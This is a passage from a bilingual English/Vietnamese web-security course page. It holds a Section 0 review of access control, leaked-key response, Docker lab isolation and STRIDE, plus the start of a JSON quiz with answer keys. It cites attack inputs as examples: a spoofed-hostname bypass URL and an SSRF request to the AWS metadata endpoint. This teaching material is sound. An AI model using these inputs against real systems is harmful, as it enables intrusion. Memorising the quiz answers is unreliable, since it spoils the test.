<li><strong>"You just pushed <code>.env</code> with production keys to a public GitHub repo 5 minutes ago. What do you do FIRST?"</strong> — Revoke and rotate every exposed key immediately and audit usage logs, because bots scrape public GitHub events right away; only after rotating do you scrub Git history and enable secret scanning / push protection (<code>git rm</code> alone never erases old commits).</li>
<li><strong>"Why isn't <code>ufw deny 3000</code> enough when you run <code>docker run -p 3000:3000</code> on Linux?"</strong> — Because <code>-p 3000:3000</code> binds to <code>0.0.0.0</code>, and traffic to a published container port is DNAT'd at <code>PREROUTING</code> and routed through the <code>FORWARD</code> chain (<code>DOCKER-USER</code> → <code>DOCKER</code>) — it never passes through <code>INPUT</code>, so <code>ufw deny 3000</code> never touches it; to block external access, add rules in <code>DOCKER-USER</code> or bind explicitly to <code>-p 127.0.0.1:3000:3000</code> and drop unnecessary container privileges.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — confusing "looks careful" habits with real security boundaries.</strong> Most wrong answers in this quiz (and most painful mistakes in student projects) come from four illusions: thinking HTTPS + JWT + hiding a button replaces server-side authorization; thinking <code>git rm .env</code> or making a leaked repo private removes the need to rotate keys; thinking <code>ufw deny 3000</code> stops <code>-p 3000:3000</code> or <code>startsWith('http://127.0.0.1')</code> stops spoofed hostnames; and thinking a threat model done in Week 1 stays valid after Sprint 4 adds new upload or OAuth flows. Always locate the <em>trust boundary</em> and ask what an attacker who ignores your UI can send straight to the server.</p>
</div>

<div class="note-ct">
  <p><strong>How to use your score:</strong> Every missed question points back to a specific Section 0 lesson and runnable demo — Q1–2 map to <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Lesson 0.8 (Start here 1/2)</a>, Q3–4 to <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Lesson 0.9 (Start here 2/2)</a>, Q5–6 to <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1 (A safe lab in Docker)</a>, and Q7–8 to <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2 (Threat modelling in 20 minutes)</a>. Every major case study from Section 0 — Capital One (2019, SSRF to <code>169.254.169.254</code>), Equifax (2017, CVE-2017-5638), Log4Shell (2021, CVE-2021-44228), Uber (2016, AWS keys in a private GitHub repo accessed via an engineer's personal account without MFA), Facebook "View As" (2018, cross-feature token leak), Kinsing/TeamTNT (exposed Docker APIs), plus real student-project findings (a leaked <code>NEXT_PUBLIC_*</code> key and unrevoked sessions after password changes, alongside pre-account OAuth merge and presigned-upload bugs — pre-signed URLs letting clients upload directly to a bucket — caught safely via code review and local lab reproduction before any production exploitation) — shows why Section 0's mindset is the foundation for every chapter ahead.</p>
</div>

<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 Official Project</span><span class="lc-sub">Reference the latest OWASP Top 10:2025 categories and compare how risks evolved from 2021.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Modeling Cheat Sheet</span><span class="lc-sub">Quick refresher on Adam Shostack's 4 questions, trust boundaries, DFDs, and STRIDE.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">OWASP Docker Security Cheat Sheet</span><span class="lc-sub">Review container hardening flags, capability dropping, resource limits, and why docker.sock must stay off-limits.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Review Lab 0.3 — Section 0 Lab &amp; Project Milestone 0</span><span class="lc-sub">Revisit the hands-on ClubPass audit and verify your Project Milestone 0 deliverables before Chapter 1.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next up: Chapter 1, Lesson 1.1 — SQL injection, seen and fixed</span><span class="lc-sub">Put your safe local lab to work: reproduce SQL injection in Node.js, fix it with parameterized queries, and lock it with tests.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bài 0.4 · Kiểm tra</span>
<h2>Kiểm tra độ vững Chương 0: Tư duy bảo mật, Sự cố thật, Phòng lab an toàn và STRIDE</h2>
<p class="lead">Tám câu hỏi tình huống rà soát thiết kế, xử lý sự cố và cấu hình phòng lab bám sát toàn bộ Mục 0 (từ Bài 0.8, 0.9, 0.1, 0.2 tới Lab 0.3). Bạn có 12 phút — hãy đọc từng tình huống như một lập trình viên backend đang soát phiếu việc của đồng đội trước giờ deploy.</p>

<div class="callout ok">
<p><strong>Mục tiêu: đạt từ 7/8 câu trở lên.</strong> Đề không kiểm học thuộc định nghĩa — mỗi câu đặt bạn vào một quyết định thực tế ở đồ án nhóm SWP391 hoặc kỳ thực tập (OJT), nơi những lối tắt "nhìn qua có vẻ an toàn" lại gãy ngay lập tức. Bốn thói quen cốt lõi cần nắm chắc trước khi sang Chương 1: không bao giờ nhầm HTTPS, đăng nhập JWT hay ẩn nút trên React với phân quyền ở máy chủ (0.8); <em>thu hồi và xoay khoá trước tiên</em> khi lộ bí mật thay vì tin vào <code>git rm</code> hay nhét khoá vào <code>NEXT_PUBLIC_*</code> (0.9); cô lập phòng lab Docker cục bộ trên <code>127.0.0.1</code> kèm chốt phạm vi bằng <code>new URL()</code> và luật đạo đức nghiêm ngặt (0.1); và duy trì bản mô hình hoá mối đe doạ STRIDE 20 phút sống theo từng thay đổi tính năng (0.2). Nhớ luật đạo đức không thương lượng: chỉ thử payload tấn công trên phòng lab cục bộ <code>127.0.0.1</code> của chính bạn hoặc mục tiêu có uỷ quyền hợp pháp.</p>
</div>

<h3>Tự kiểm trước khi làm</h3>
<p>Trước khi bấm bắt đầu, hãy tự rà xem bạn đã giải thích trôi chảy 7 thói quen nền tảng sau của Mục 0 bằng lời của mình chưa:</p>
<ul>
<li>Tôi giải thích được vì sao HTTPS, token JWT hợp lệ (JSON Web Token — thẻ đăng nhập có chữ ký chỉ chứng minh <em>ai</em> đang gọi) và việc ẩn nút trên giao diện React không bao giờ chặn được IDOR (Insecure Direct Object Reference — đổi mã ID để đọc/sửa dữ liệu của người khác), và vì sao bắt buộc kiểm chủ sở hữu ở máy chủ (trả <code>403</code>, hoặc <code>404</code> khi cần giấu sự tồn tại của bản ghi — Bài 0.8).</li>
<li>Tôi nắm chuẩn bản đồ OWASP Top 10:2025 đối chiếu sang 2021 — đặc biệt <strong>A01:2025 Broken Access Control</strong> (Phân quyền hỏng) vẫn đứng số 1 và đã gộp cả SSRF (Server-Side Request Forgery — giả mạo yêu cầu từ phía máy chủ, trước là A10:2021), <strong>A03:2025</strong> là Lỗi chuỗi cung ứng phần mềm (Software Supply Chain Failures), <strong>A05:2025</strong> là Injection, <strong>A06:2025</strong> là Thiết kế thiếu an toàn (Insecure Design), và <strong>A10:2025</strong> là Xử lý sai điều kiện ngoại lệ (Mishandling of Exceptional Conditions) — đồng thời phân biệt rõ <em>Vulnerability</em> (Lỗ hổng), <em>Threat</em> (Mối đe doạ), <em>Exploit</em> (Khai thác) và <em>Risk</em> (Rủi ro) (Bài 0.8).</li>
<li>Tôi biết đúng thứ tự xử lý khi lỡ đẩy tệp <code>.env</code> lên kho GitHub công khai (thu hồi và xoay khoá <em>trước tiên</em>, rà log sử dụng, sau đó mới dọn lịch sử Git và bật quét bí mật — không bao giờ dừng ở <code>git rm</code>) và hiểu vì sao khoá API bên thứ ba phải nằm ở biến môi trường máy chủ phía sau backend proxy (máy chủ trung gian) thay vì đặt trong biến <code>NEXT_PUBLIC_*</code> gửi xuống trình duyệt (Bài 0.9).</li>
<li>Tôi chẩn đoán được hai lỗi tinh vi từng gặp trong một dự án sinh viên thật: lỗi gộp tài khoản OAuth chiếm tài khoản trước (pre-account hijacking — phải đặt <code>password</code> về <code>null</code> và thu hồi toàn bộ session/refresh token đang có khi gộp OAuth vào tài khoản chưa xác thực email) và lỗi rò kênh thời gian (timing side-channel) khi so bí mật bằng <code>===</code> thay vì băm cả hai vế bằng SHA-256 (hoặc HMAC) rồi gọi <code>crypto.timingSafeEqual</code> (Node.js) hoặc <code>MessageDigest.isEqual</code> (Java) trên hai digest cùng độ dài (so độ dài byte sớm trước <code>timingSafeEqual</code> tránh <code>RangeError</code> và không lộ nội dung nhưng vẫn lộ độ dài secret) (Bài 0.9 &amp; Lab 0.3).</li>
<li>Tôi dựng được OWASP Juice Shop an toàn trên chính máy tính cá nhân với <code>-p 127.0.0.1:3000:3000 --rm --cap-drop=ALL --security-opt=no-new-privileges --memory=512m --pids-limit=256</code> và không gắn thư mục máy thật, đồng thời giải thích được vì sao traffic tới cổng publish <code>-p 3000:3000</code> bị DNAT ở <code>PREROUTING</code> rồi đi đường <code>FORWARD</code> (<code>DOCKER-USER</code> → <code>DOCKER</code>), không qua chuỗi <code>INPUT</code> nên <code>ufw deny 3000</code> không chạm tới (muốn chặn phải đặt luật ở chuỗi <code>DOCKER-USER</code> hoặc bind <code>127.0.0.1</code>), và vì sao <code>--privileged</code> hay gắn <code>/var/run/docker.sock</code> dẫn tới chiếm quyền máy chủ (Bài 0.1).</li>
<li>Tôi giải thích được vì sao kiểm URL mục tiêu phòng lab bằng <code>startsWith('http://127.0.0.1')</code> bị vượt qua ngay bằng <code>http://127.0.0.1.evil.example:3000/</code>, vì sao phân tích bằng <code>new URL()</code> (kiểm <code>protocol</code>, cấm <code>username</code>/<code>password</code>, khớp chính xác <code>hostname</code> loopback — địa chỉ vòng lặp nội bộ — và danh sách trắng cổng lab) vá được tận gốc, và vì sao thử payload lên bất kỳ trang web thật nào không có văn bản uỷ quyền đều là trái phép kể cả khi không tải dữ liệu về (Bài 0.1).</li>
<li>Tôi thực hiện được buổi mô hình hoá mối đe doạ 20 phút (Threat Modelling) theo 4 câu hỏi của Adam Shostack (Đang xây gì? Điều gì có thể sai? Xử lý thế nào? Đã đủ tốt chưa?), soi đủ 6 chữ STRIDE (Spoofing — Giả mạo, Tampering — Can thiệp, Repudiation — Chối bỏ, Information Disclosure — Lộ thông tin, Denial of Service — Từ chối dịch vụ, Elevation of Privilege — Leo thang đặc quyền) tại mọi ranh giới tin cậy (Trust Boundary), và cập nhật lại mô hình mỗi khi thêm tính năng hay điểm giao mới (Bài 0.2).</li>
</ul>

<h3>Ôn nhanh mạch Chương 0 trong 30 giây</h3>
<p><strong>Liên tưởng đời thường:</strong> hãy hình dung việc xây một toà nhà trước ngày khai trương. Bạn không chờ đổ bê tông khô rồi mới hỏi ổ khoá đặt ở đâu — bạn đi một vòng quanh bản vẽ trước (<strong>Bài 0.2 STRIDE</strong>), chạy các thí nghiệm hoá chất rủi ro bên trong tủ hút kính kín thay vì ngoài hành lang đông người (<strong>Bài 0.1 phòng lab Docker</strong>), tuyệt đối không in mã két sắt lên tờ rơi phát ngoài đường hay để quên ổ khoá dự phòng của người lạ trên tủ đồ (<strong>Bài 0.9 bảo vệ bí mật &amp; OAuth</strong>), và bố trí bảo vệ kiểm thẻ thật ở cửa sau thay vì chỉ sơn che tay nắm cửa trên tấm sơ đồ sảnh trước (<strong>Bài 0.8 phân quyền tại máy chủ</strong>).</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">0.8 · Tư duy</span>
    <span class="lz-t">Giữ chốt ở máy chủ</span>
    <span class="lz-d">HTTPS, đăng nhập JWT và ẩn nút giao diện không bao giờ thay được kiểm chủ sở hữu ở server. Nắm chắc OWASP Top 10:2025, bộ ba CIA (bảo mật – toàn vẹn – sẵn sàng) và Lỗ hổng vs. Khai thác.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.9 · Lỗi thật</span>
    <span class="lz-t">Giữ bí mật &amp; luồng xác thực</span>
    <span class="lz-d">Xoay khoá lộ trước tiên (không tin <code>git rm</code>), giấu khoá API sau backend proxy, xoá mật khẩu cũ kèm thu hồi session/token khi gộp OAuth chưa xác thực và băm + so bằng <code>timingSafeEqual</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.1 · Lab an toàn</span>
    <span class="lz-t">Cô lập &amp; đúng luật</span>
    <span class="lz-d">Gắn lab cứng vào <code>127.0.0.1</code> (cổng publish đi đường <code>FORWARD</code>, không qua UFW <code>INPUT</code>), hạ đặc quyền container, cấm gắn <code>docker.sock</code>, kiểm URL bằng <code>new URL()</code> và chỉ thử trên mục tiêu hợp pháp.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.2 · STRIDE</span>
    <span class="lz-t">Vẽ ranh giới trước khi code</span>
    <span class="lz-d">Trả lời 4 câu hỏi Shostack trong 20 phút, soi các ranh giới tin cậy giao giữa tính năng bằng S–T–R–I–D–E, đặt rate limit (giới hạn tần suất) theo <code>actor.userId</code> đã xác thực và khoá bằng test.</span>
  </div>
</div>

<p>Trước khi rời Mục 0 bước sang Chương 1 (Injection), hãy hình dung cách 4 cổng nền tảng từ Lab 0.3 xếp chồng bảo vệ mọi dự án bạn làm:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Cổng 1 · Phòng lab cô lập</span>
    <span class="lz-v">Ràng buộc container chỉ trên loopback (<code>127.0.0.1</code>), hạ toàn bộ capability (quyền hạn hạt nhân) Linux, không gắn thư mục máy thật, chỉ dùng dữ liệu giả và gác phạm vi bằng <code>new URL()</code>.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Cổng 2 · Bí mật &amp; xác thực sạch</span>
    <span class="lz-v">Dùng danh sách trắng cấu hình công khai, đặt khoá API bên thứ ba sau backend proxy, so bí mật thời gian hằng (băm cả hai vế trước khi gọi <code>timingSafeEqual</code>) và dọn mật khẩu kèm thu hồi session/token cũ khi gộp OAuth tài khoản chưa xác thực.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Cổng 3 · Thiết kế STRIDE sống</span>
    <span class="lz-v">Lập bản đồ tài sản, kẻ tấn công, bề mặt tấn công và ranh giới tin cậy trước mỗi sprint — đặc biệt tại điểm giao giữa hai tính năng — để chặn A06:2025 Insecure Design.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Cổng 4 · Chốt server &amp; test CI</span>
    <span class="lz-v">Xác minh token có chữ ký, chủ sở hữu/vai trò, danh sách trắng đầu vào, audit log (nhật ký kiểm toán) và giới hạn tần suất theo danh tính đã xác thực, khoá vĩnh viễn bằng test hồi quy.</span>
  </div>
</div>

<h3>Ở công ty: một buổi rà soát thiết kế đầu sprint</h3>
<p>Hình dung một buổi họp đầu sprint khi bạn đi thực tập OJT: đồng đội đề xuất thêm nhanh tính năng "Nhập ảnh đại diện từ URL + Xuất hoá đơn nhóm" và định dựng một bản ứng dụng thử có mở sẵn chế độ debug lên VPS dùng chung để bắn thử payload. Trước khi ai kịp viết một dòng route nào, kỹ sư senior chặn phiếu việc lại bằng đúng 3 chốt kiểm của Mục 0:</p>
<ul>
<li><strong>Cô lập lab &amp; đạo đức (0.1):</strong> <em>"Tuyệt đối không dựng bản thử cố ý hạ bảo mật hay mở debug lên VPS công cộng — chạy cục bộ trong Docker gắn <code>127.0.0.1</code> kèm <code>--cap-drop=ALL</code> và dữ liệu giả hoàn toàn, và không bao giờ chạy payload thử lên bất kỳ máy chủ thật nào ngoài phạm vi được uỷ quyền bằng văn bản."</em></li>
<li><strong>Ranh giới bí mật &amp; cấu hình (0.9):</strong> <em>"Không để khoá API tạo hoá đơn trong <code>NEXT_PUBLIC_*</code> hay đẩy lên Git; gọi qua backend proxy đọc biến môi trường lúc chạy, và so mọi secret webhook nội bộ bằng cách băm cả hai vế với SHA-256 (hoặc HMAC) rồi gọi <code>crypto.timingSafeEqual</code> trên hai digest cùng độ dài thay vì <code>===</code>."</em></li>
<li><strong>Cập nhật STRIDE 20 phút (0.2 &amp; 0.8):</strong> <em>"Đưa ngay hai luồng nhập URL và xuất hoá đơn vào bản threat model đang dùng: vá SSRF (A01:2025 — bài học chính từ Capital One 2019) ở URL ảnh đại diện bằng allowlist host, phân giải DNS rồi chặn IP loopback/link-local/private (<code>169.254.0.0/16</code>), không follow redirect và bật IMDSv2 trên EC2 (hop limit 1); kiểm quyền chủ hoá đơn tại server (không chỉ ẩn nút trên React), ghi mọi lượt xuất vào <code>audit_logs</code> (R), và giới hạn tần suất theo <code>actor.userId</code> đã xác thực thay vì header IP do client gửi (D)."</em></li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p>Ba câu hỏi nền tảng Mục 0 dưới đây xuất hiện rất đều ở vòng phỏng vấn thực tập OJT và backend junior — hãy nắm chắc câu đáp án lõi một dòng trước khi diễn giải thêm:</p>
<ul>
<li><strong>"Web đã có HTTPS, đăng nhập JWT và React đã ẩn nút admin — vậy còn lỗ hổng gì nữa?"</strong> — HTTPS chỉ mã hoá đường truyền, JWT chứng minh danh tính người gọi (không chứng minh quyền sở hữu bản ghi), còn ẩn nút ở UI vượt qua trong một giây bằng <code>curl</code>; thiếu kiểm chủ sở hữu và vai trò ở server thì API vẫn hở IDOR / Broken Access Control (A01:2025).</li>
<li><strong>"Bạn vừa lỡ đẩy tệp <code>.env</code> chứa khoá production lên kho GitHub công khai 5 phút trước. Việc ĐẦU TIÊN cần làm là gì?"</strong> — Thu hồi và xoay ngay toàn bộ khoá bị lộ rồi tra log sử dụng, vì bot tự động quét sự kiện công khai trên GitHub gần như tức thì; chỉ sau khi xoay khoá mới dọn lịch sử Git và bật secret scanning / push protection (quét bí mật và chặn đẩy bí mật — <code>git rm</code> một mình không xoá commit cũ).</li>
<li><strong>"Vì sao đã chạy <code>ufw deny 3000</code> trên Linux mà <code>docker run -p 3000:3000</code> vẫn bị bên ngoài truy cập được?"</strong> — Vì <code>-p 3000:3000</code> lắng nghe trên <code>0.0.0.0</code>, còn traffic tới cổng publish bị DNAT ở <code>PREROUTING</code> rồi đi đường <code>FORWARD</code> (<code>DOCKER-USER</code> → <code>DOCKER</code>), không qua <code>INPUT</code> nên <code>ufw deny 3000</code> không chạm tới; muốn chặn phải đặt luật ở chuỗi <code>DOCKER-USER</code> hoặc bind <code>-p 127.0.0.1:3000:3000</code> và hạ các đặc quyền không cần thiết của container.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — nhầm thói quen "nhìn có vẻ cẩn thận" với ranh giới bảo mật thật.</strong> Phần lớn câu trả lời sai trong bài kiểm tra này (và phần lớn lỗi đau nhất trong đồ án sinh viên) đều rơi vào bốn ảo giác: tưởng HTTPS + JWT + ẩn nút giao diện thay được kiểm phân quyền ở server; tưởng <code>git rm .env</code> hay đổi kho sang chế độ riêng tư là khỏi cần xoay khoá; tưởng <code>ufw deny 3000</code> chặn được <code>-p 3000:3000</code> hay <code>startsWith('http://127.0.0.1')</code> chặn được tên miền giả; và tưởng bản mô hình hoá mối đe doạ làm hồi Tuần 1 vẫn đủ dùng sau khi Sprint 4 thêm luồng upload hay gộp OAuth mới. Luôn tìm đúng <em>ranh giới tin cậy</em> và tự hỏi: một kẻ xấu bỏ qua giao diện web của bạn có thể gửi thẳng gì lên máy chủ?</p>
</div>

<div class="note-ct">
  <p><strong>Cách dùng kết quả sau khi nộp bài:</strong> Sai câu nào, hãy quay thẳng về đúng bài dạy tương ứng ở Mục 0 và chạy lại script trên máy trước khi đi tiếp — Câu 1–2 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bài 0.8 (Bắt đầu tại đây 1/2)</a>, Câu 3–4 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bài 0.9 (Bắt đầu tại đây 2/2)</a>, Câu 5–6 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1 (Phòng thí nghiệm an toàn trong Docker)</a>, và Câu 7–8 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2 (Mô hình hoá mối đe doạ trong 20 phút)</a>. Mọi sự cố lớn đã phân tích trong Mục 0 — Capital One (2019, SSRF tới <code>169.254.169.254</code>), Equifax (2017, CVE-2017-5638), Log4Shell (2021, CVE-2021-44228), Uber (2016, khoá AWS nằm trong kho GitHub riêng tư, kẻ tấn công vào được qua tài khoản cá nhân của kỹ sư không bật MFA), Facebook "View As" (2018, rò access token khi 3 tính năng giao nhau), Kinsing/TeamTNT (quét Docker API hở), cùng các bài học từ dự án sinh viên thật (lộ khoá <code>NEXT_PUBLIC_*</code> và phiên cũ không bị thu hồi khi đổi mật khẩu, bên cạnh lỗi gộp OAuth chiếm tài khoản trước và lỗi presigned upload — URL ký sẵn để upload thẳng lên bucket — được phát hiện an toàn qua rà soát mã/tái hiện trong lab trước khi có khai thác trên production) — đều cho thấy tư duy Mục 0 chính là nền móng cho toàn bộ 11 chương phía trước.</p>
</div>

<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 Official Project</span><span class="lc-sub">Tra cứu trang chính thức OWASP Top 10:2025 và đối chiếu thay đổi so với bản 2021.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Modeling Cheat Sheet</span><span class="lc-sub">Ôn nhanh 4 câu hỏi của Adam Shostack, ranh giới tin cậy, sơ đồ DFD và bảng STRIDE.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">OWASP Docker Security Cheat Sheet</span><span class="lc-sub">Xem lại các cờ tăng cứng container, hạ capability, giới hạn tài nguyên và vì sao tuyệt đối cấm gắn docker.sock.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Ôn lại Bài 0.3 — Lab Chương 0 + Mốc dự án 0</span><span class="lc-sub">Quay lại rà soát ClubPass và kiểm đủ đầu ra Mốc dự án 0 cho đề tài xuyên suốt của bạn trước khi sang Chương 1.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bước tiếp: Chương 1, Bài 1.1 — SQL injection, thấy tận mắt và vá</span><span class="lc-sub">Đưa phòng lab cục bộ vào thực chiến: tự tay tái hiện SQL injection bằng Node.js, vá bằng truy vấn tham số hoá và khoá chặt bằng test.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "In your team's LabFlow API (Express + React), GET /api/bookings/:id and DELETE /api/bookings/:id sit behind HTTPS and Cloudflare, check a valid JWT login token, and hide the \"Delete\" button in React for normal students. During testing, a logged-in student runs curl against GET /api/bookings/102 (another student's booking) and gets the full JSON record. Why did HTTPS, JWT authentication, and UI hiding fail to stop this, which OWASP Top 10:2025 category is it, and what is the root-cause fix?|||Trong API LabFlow của nhóm bạn (Express + React), GET /api/bookings/:id và DELETE /api/bookings/:id chạy sau HTTPS và Cloudflare, kiểm tra JWT đăng nhập hợp lệ, và giao diện React đã ẩn nút \"Xoá\" với sinh viên thường. Khi thử nghiệm, một sinh viên đã đăng nhập gọi curl tới GET /api/bookings/102 (lịch đặt của bạn khác) và nhận trọn bản ghi JSON. Vì sao HTTPS, JWT và việc ẩn nút không chặn được, đây là mục nào của OWASP Top 10:2025, và cách vá tận gốc là gì?",
            "options": [
              "Move the ownership check into a React route guard and upgrade TLS from 1.2 to 1.3 with HSTS so the browser refuses to send GET /api/bookings/102 for non-owners; this falls under A04:2025 Cryptographic Failures.|||Chuyển bước kiểm chủ sở hữu vào route guard trên React và nâng TLS từ 1.2 lên 1.3 kèm HSTS để trình duyệt từ chối gửi GET /api/bookings/102 khi không phải chủ; lỗi này thuộc nhóm A04:2025 Cryptographic Failures.",
              "HTTPS encrypts transit, JWT proves identity (not ownership), and UI hiding is cosmetic; this is IDOR (A01:2025 Broken Access Control) — enforce booking.ownerId === req.user.id on the server (403/404) plus a regression test.|||HTTPS chỉ mã hoá đường truyền, JWT chứng minh danh tính (không chứng minh quyền sở hữu), còn ẩn nút chỉ là giao diện; đây là IDOR (A01:2025) — kiểm booking.ownerId === req.user.id ở server (403/404) kèm test hồi quy.",
              "Switch Cloudflare's managed WAF to strict mode so the reverse proxy decrypts TLS, inspects each incoming JSON request and path parameter automatically, and blocks any student requesting a booking ID belonging to someone else.|||Bật chế độ nghiêm ngặt cho WAF của Cloudflare để reverse proxy giải mã TLS, tự động soi từng tham số đường dẫn và nội dung request gửi tới, rồi chặn bất kỳ sinh viên nào gọi mã lịch đặt thuộc về tài khoản khác.",
              "Replace JWT tokens with random opaque session cookies stored in Redis without editing the booking route handler, because Broken Access Control (A07:2025) only occurs when an application relies on stateless JWTs.|||Đổi token JWT sang cookie phiên ngẫu nhiên không đoán được lưu trong Redis mà không cần sửa route đặt phòng, vì Phân quyền hỏng (A07:2025) chỉ xảy ra khi ứng dụng dùng JWT không trạng thái phía client."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right: HTTPS encrypts the channel between client and server, a valid JWT only proves authentication (who is calling — a real logged-in account), and React UI rules never run when an attacker calls the API directly with curl. Failing to verify record ownership on the server is IDOR under A01:2025 Broken Access Control (also A01:2021). Fix it directly in backend code (checking booking.ownerId === req.user.id, returning 403 or 404 when avoiding ID enumeration) and lock it with an automated regression test. C is the most tempting trap: even when a WAF or reverse proxy terminates TLS and reads HTTP requests, it does not know your database's ownership mapping (who owns booking 102) — only your application server knows. A keeps the check on the untrusted client and misclassifies the bug as A04 Cryptographic Failures. D confuses authorization with session format (and A07:2025 is Authentication Failures, not Broken Access Control).|||B đúng: HTTPS chỉ mã hoá đường ống truyền tin giữa client và máy chủ, JWT hợp lệ chỉ chứng minh xác thực (ai đang gọi — một tài khoản đã đăng nhập thật), còn logic ẩn nút ở React hoàn toàn không chạy khi kẻ xấu gọi thẳng API bằng curl. Thiếu bước kiểm quyền sở hữu bản ghi ở máy chủ chính là IDOR thuộc A01:2025 Broken Access Control (cũng là A01:2021). Phải kiểm trực tiếp trong code backend (booking.ownerId === req.user.id, trả 403 hoặc 404 nếu muốn tránh liệt kê ID) và khoá bằng test hồi quy tự động. C là bẫy dễ nhầm nhất: ngay cả khi WAF hay reverse proxy giải mã TLS và đọc được gói HTTP, nó không biết bảng dữ liệu của bạn quy định lịch 102 thuộc về ai — chỉ code ứng dụng mới biết. A vẫn đặt chốt ở phía client không đáng tin và xếp nhầm sang A04 Cryptographic Failures. D nhầm phân quyền với định dạng phiên (và A07:2025 là Authentication Failures, không phải Broken Access Control)."
          },
          {
            "question": "In a backend OJT interview, the interviewer shows you an avatar-import route that runs fetch(req.body.avatarUrl) with no host or IP restrictions, allowing an attacker to supply http://169.254.169.254/latest/meta-data/ on AWS EC2 (mirroring the Capital One 2019 SSRF incident). They ask: (1) where does SSRF sit in OWASP Top 10:2025 compared to 2021, and (2) which part is the Vulnerability versus the Exploit?|||Trong buổi phỏng vấn thực tập OJT backend, người phỏng vấn đưa ra một route nhập ảnh đại diện gọi thẳng fetch(req.body.avatarUrl) không giới hạn tên miền hay IP, khiến kẻ xấu gửi được http://169.254.169.254/latest/meta-data/ trên AWS EC2 (tương tự kiểu SSRF trong sự cố Capital One 2019). Họ hỏi: (1) SSRF nằm ở đâu trong OWASP Top 10:2025 so với bản 2021, và (2) đâu là Lỗ hổng (Vulnerability) còn đâu là Khai thác (Exploit)?",
            "options": [
              "SSRF stays in its own standalone category A10:2025 (unchanged from A10:2021); the Vulnerability is the external attacker trying to steal AWS credentials, while the Exploit is the unvalidated fetch(req.body.avatarUrl) line in your backend code.|||SSRF vẫn đứng riêng ở mục A10:2025 (giữ nguyên từ A10:2021); Lỗ hổng (Vulnerability) là kẻ tấn công tìm cách trộm thông tin AWS, còn Khai thác (Exploit) là dòng fetch(req.body.avatarUrl) chưa kiểm tra trong mã backend.",
              "SSRF was merged into A05:2025 Injection (previously A03:2021) because the attacker injects a URL string; Vulnerability and Exploit are interchangeable names for the AWS 169.254.169.254 metadata endpoint itself.|||SSRF đã được gộp vào A05:2025 Injection (trước là A03:2021) vì kẻ xấu chèn chuỗi URL; Lỗ hổng (Vulnerability) và Khai thác (Exploit) là hai tên gọi tương đương cho chính dịch vụ metadata 169.254.169.254 của AWS.",
              "SSRF moved into A03:2025 Software Supply Chain Failures because fetch is bundled into the Node.js runtime; the Vulnerability is AWS IAM permissions, and the Exploit is the total business loss after customer data leaks.|||SSRF được chuyển sang A03:2025 Software Supply Chain Failures vì fetch là API đóng gói sẵn trong Node.js; Lỗ hổng (Vulnerability) là quyền AWS IAM, còn Khai thác (Exploit) là tổng thiệt hại sau khi lộ dữ liệu khách hàng.",
